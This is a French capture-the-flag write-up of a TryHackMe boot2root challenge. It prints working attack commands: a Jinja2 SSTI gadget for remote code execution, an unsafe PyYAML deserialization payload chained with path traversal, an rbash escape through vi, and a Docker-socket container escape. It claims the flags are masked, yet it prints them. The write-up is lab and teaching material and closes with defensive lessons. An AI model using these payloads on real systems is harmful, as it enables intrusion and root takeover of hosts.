# TryHackMe — SQ6: The Matryoshka

| | |
|---|---|
| **Plateforme** | TryHackMe, Advent of Cyber 2026 — SideQuest |
| **Catégorie** | Boot2Root + Nesting |
| **Difficulté** | Hard |
| **Cible** | un unique hôte, **~278 ports** (portspoof) |

> *« Scan it and it's noise all the way down: dozens of services, half of them lying about what they are, the famous ports serving decoys, the real doors hidden in the static. »*

Six flags, un pivot en poupées russes : **portail web → pipeline d'ingestion → gateway → runner de déploiement → hôte**, plus une Redis isolée. La vraie difficulté n'est aucun exploit (ils sont scolaires), c'est le **tri** : prouver ce qui est réel avant de l'attaquer.

> Valeurs `THM{...}` masquées (event en cours).

---

## Recon : 278 ports de mensonges, et le tri qui tranche

`nmap -p- --min-rate 4000` → ~278 ports ouverts en bandes contiguës (1500–1549, 2300–2349, 4100–4149, 5700–5749, 7300–7349, …). C'est **portspoof** : chaque port répond une bannière crédible pour saboter `nmap -sV`. Grab de bannière = inutile.

**Ce qui marche : dédup par hash de corps.** On récupère la racine HTTP de chaque port, on hash le corps, on regroupe : les leurres renvoient des pages identiques et s'effondrent sur un même hash ; un **hash unique = vraie app**.

```bash
cat ports.txt | xargs -P30 -I{} sh -c 'b=$(curl -s -m4 http://$T:{}/); h=$(printf "%s" "$b"|md5sum|cut -c1-8); t=$(printf "%s" "$b"|grep -oiE "<title>[^<]*"); echo "{} $h $t"' | sort -k2,2
```

Pour les services non-HTTP (FTP/SSH/Redis), même logique au niveau protocole : seule la réponse **unique** est réelle. Le brouillard se dissipe sur une vraie stack : un **Operator Portal** (SSTI, port ~5723), un **FTP d'ingestion**, un **SSH gate** (le seul `OpenSSH_9.7`), et **une** Redis.

> Les ports ci-dessous sont ceux de mon instance ; ils changent à chaque lancement — c'est le hash-dedup qui les trouve, pas une liste figée.

## Flag 6 — « Find the warm room first » (Redis isolée)

L'indice de l'insider : trouver la *warm room* d'abord. Parmi ~26 ports qui répondent `+PONG` (portspoof), **un seul** a un vrai keyspace : on envoie `KEYS *` partout et on cherche celui aux clés `cypher:*`.

```bash
printf 'KEYS *\r\n' | nc $T 2341     # -> cypher:note, cypher:side_flag
printf 'GET cypher:side_flag\r\n' | nc $T 2341
```

→ **flag #6** `THM{nothing_in_this_town_is_where_it_should_be}`
(et `cypher:note` = *« nothing in this town is on the port you expect »* — l'énoncé du défi.)

## Flag 1 — Premier mur (SSTI → RCE)

Le vrai portail (Flask derrière une **fausse** bannière Apache/2.4.49 — appât CVE-2021-41773) a un formulaire `GET /status?node=`. Attention : plusieurs apps rendent `{{7*7}}`→49 mais sont des **calculatrices sandboxées** ; seul le portail est du vrai Jinja2 :

```bash
curl -sG --data-urlencode "node={{7*'7'}}" http://$T:5723/status   # -> 7777777 = vrai Jinja2
```

Gadget Jinja2 → RCE **root** dans le conteneur :
```bash
node={{cycler.__init__.__globals__.os.popen('id;cat /app/flag.txt').read()}}
```

→ **flag #1** `THM{the_portal_was_only_the_first_wall}`
Le conteneur contient aussi `/etc/relay/pipeline.conf` : **drop (FTP anonyme) → collector → builder**. C'est la route du flag 2.

## Flag 2 — Nourrir le flux (FTP → `yaml.load` non sûr)

Le vrai dropbox FTP anonyme (celui qui a un dossier `processed/`, pas le leurre `incoming/`) accepte des logs `timestamp|source|message`. Un *collector* range chaque ligne sous un chemin **construit depuis `source`** (traversal), un *builder* compile tout `.yml` de `normalized/manifests/` avec un **`yaml.load` non sûr**. Deux bugs chaînés :

```
2026-...|../manifests/pwn.yml|!!python/object/apply:os.system ['<cmd>']
```

Pièges qui coûtent cher :
- **Jamais de `|`** dans `<cmd>` (c'est le délimiteur) ni de `"` (collision avec le scalaire YAML) → scalaire **quotes simples**, `find ... -print -quit` au lieu d'un pipe.
- Le builder est un **autre conteneur** → il faut un canal d'exfil : ses reçus `.build` atterrissent dans un dossier visible via FTP (`processed/`). On fait donc copier le flag là :
  ```
  <cmd> = D=$(dirname $(find / -name "*.yml.build" -print -quit 2>/dev/null)); cp /opt/build/flag.txt $D/F2FLAG
  ```
  puis `RETR processed/F2FLAG`.

→ **flag #2** `THM{the_stream_compiles_what_you_feed_it}`
Bonus : l'environnement du builder fuit la suite — `RELAY_DEPLOY_USER=relay`, `RELAY_DEPLOY_PASS=...`, `RELAY_DEPLOY_HOST=gate`.

## Flag 3 — Un shell qui n'en est pas un (évasion rbash)

Ces creds ouvrent le **SSH gate** (le seul `OpenSSH_9.7`) → on tombe dans **rbash** (`PATH=/home/relay/bin`, outils : `cat echo id ls pwd vi whoami`). L'évasion classique : **`vi`** (vim) sait lancer un shell.

```bash
sshpass -p '<pass>' ssh -tt -p 4117 relay@$T \
 'vi -c ":set shell=/bin/bash" -c ":!/usr/local/bin/relay-token >/tmp/rt 2>&1" -c ":q!"'
sshpass -p '<pass>' ssh -p 4117 relay@$T 'cat /tmp/rt'   # rbash autorise / en argument
```

`relay-token` (SUID root) imprime le flag.

→ **flag #3** `THM{a_shell_that_isnt_a_shell}`

## Flag 4 — Hors de la boîte (RCE du runner de déploiement)

La gate est **dual-homed** (`172.18.0.10` + `172.20.0.3`). Le *deploy runner* vit sur le réseau `172.20.0.0`. Le PATH restreint cache les binaires, mais ils sont là (`/bin/bash`, `curl`, `nc`) — il suffit de les appeler en **chemin absolu** (astuce : piloter la gate en base64 via l'évasion `vi :!` pour éviter l'enfer de quoting AttackBox→SSH→rbash→vim).

```bash
# depuis la gate :
for i in $(seq 1 12); do curl -s -m2 -o/dev/null -w "%{http_code}\n" http://172.20.0.$i:8000/; done
# runner à 172.20.0.2:8000, son aide dit tout :
curl -s http://172.20.0.2:8000/deploy -d 'cat /host/root/host_root.flag'
```

Le corps du POST est un shell brut exécuté **root**, avec le FS hôte monté sur `/host`.

→ **flag #4** `THM{the_socket_was_the_skeleton_key}`

## Flag 5 — Dernier mur (évasion par la socket Docker)

Le flag du vault (`/opt/relay/vault/flag.txt`) est **bloqué par AppArmor**, même en root dans le sandbox. Mais le sandbox expose la clé squelette : `/host/run/docker.sock` + le binaire `/host/usr/bin/docker`. Le binaire ne tourne pas dans le conteneur minimal (libs manquantes) → on **`chroot /host`** pour utiliser les libs de l'hôte, puis on lance un **nouveau** conteneur (qui hérite du profil AppArmor *par défaut* de Docker, pas du profil restrictif du sandbox) montant `/` :

```bash
chroot /host /usr/bin/docker -H unix:///run/docker.sock run --rm \
  --security-opt apparmor=unconfined -v /:/rootfs alpine:3.20 \
  cat /rootfs/opt/relay/vault/flag.txt
```

→ **flag #5** `THM{root_in_a_box_is_not_root_on_the_mountain}`

---

## Les honeypots (reconnaître et passer son chemin)

- **Identifiants plantés** : le faux git « Cypher Forge » et l'archive de chat « #ops » sont des mocks bourrés de creds « rotated/redacted/in the vault » — purs appâts au credential-stuffing. Le **seul** vrai cred vient de l'environnement du builder (flag 2).
- **Fausses SSTI** : Ridge Sensor Browser, Collector Inspector, Snowline Monitor, Telemetry Lookup, Field Node Directory rendent `{{7*7}}`→49 mais `{{7*'7'}}` littéralement → calculatrices sandboxées, pas Jinja2.
- **Bannière Apache/2.4.49** : camouflage CVE, traversal mitigé.
- **Faux Elasticsearch (9200)**, Wiki/Build Pipeline/Metrics/Incident Desk/API Reference = pages mortes.
- **Les ports célèbres (21/22/80/443) servent du bruit portspoof.**

Le tell : statique, identique, ou auto-étiqueté mort. Un vrai service **fait** quelque chose quand on le pousse.

## Takeaways défensifs

SSTI (bind, ne concatène pas) · désérialisation (`yaml.safe_load`, valide les chemins d'écriture) · rbash n'est pas une frontière si un outil autorisé lance un shell · RCE interne non authentifiée (le runner tournait en root avec l'hôte monté) · **une `docker.sock` accessible = root sur l'hôte** · Redis non authentifiée (bind localhost + auth).

## Scripts (tous exécutés en live)

| Script | Rôle |
|---|---|
| [`svcscan.py`](scripts/svcscan.py) | tri protocolaire (Redis/FTP/SSH) à travers le portspoof |
| [`redis.py`](scripts/redis.py) / [`r6.py`](scripts/r6.py) | trouver la vraie Redis + lire le flag 6 |
| [`ssti.py`](scripts/ssti.py) | RCE SSTI du portail (flag 1) |
| [`ftp.py`](scripts/ftp.py) / [`ftpread.py`](scripts/ftpread.py) | trouver le vrai dropbox FTP |
| [`f2e.py`](scripts/f2e.py) / [`f2f.py`](scripts/f2f.py) | chaîne traversal + gadget PyYAML (flag 2) |
| [`gate.sh`](scripts/gate.sh) | pilotage de la gate via l'évasion `vi :!` (flags 3→5) |
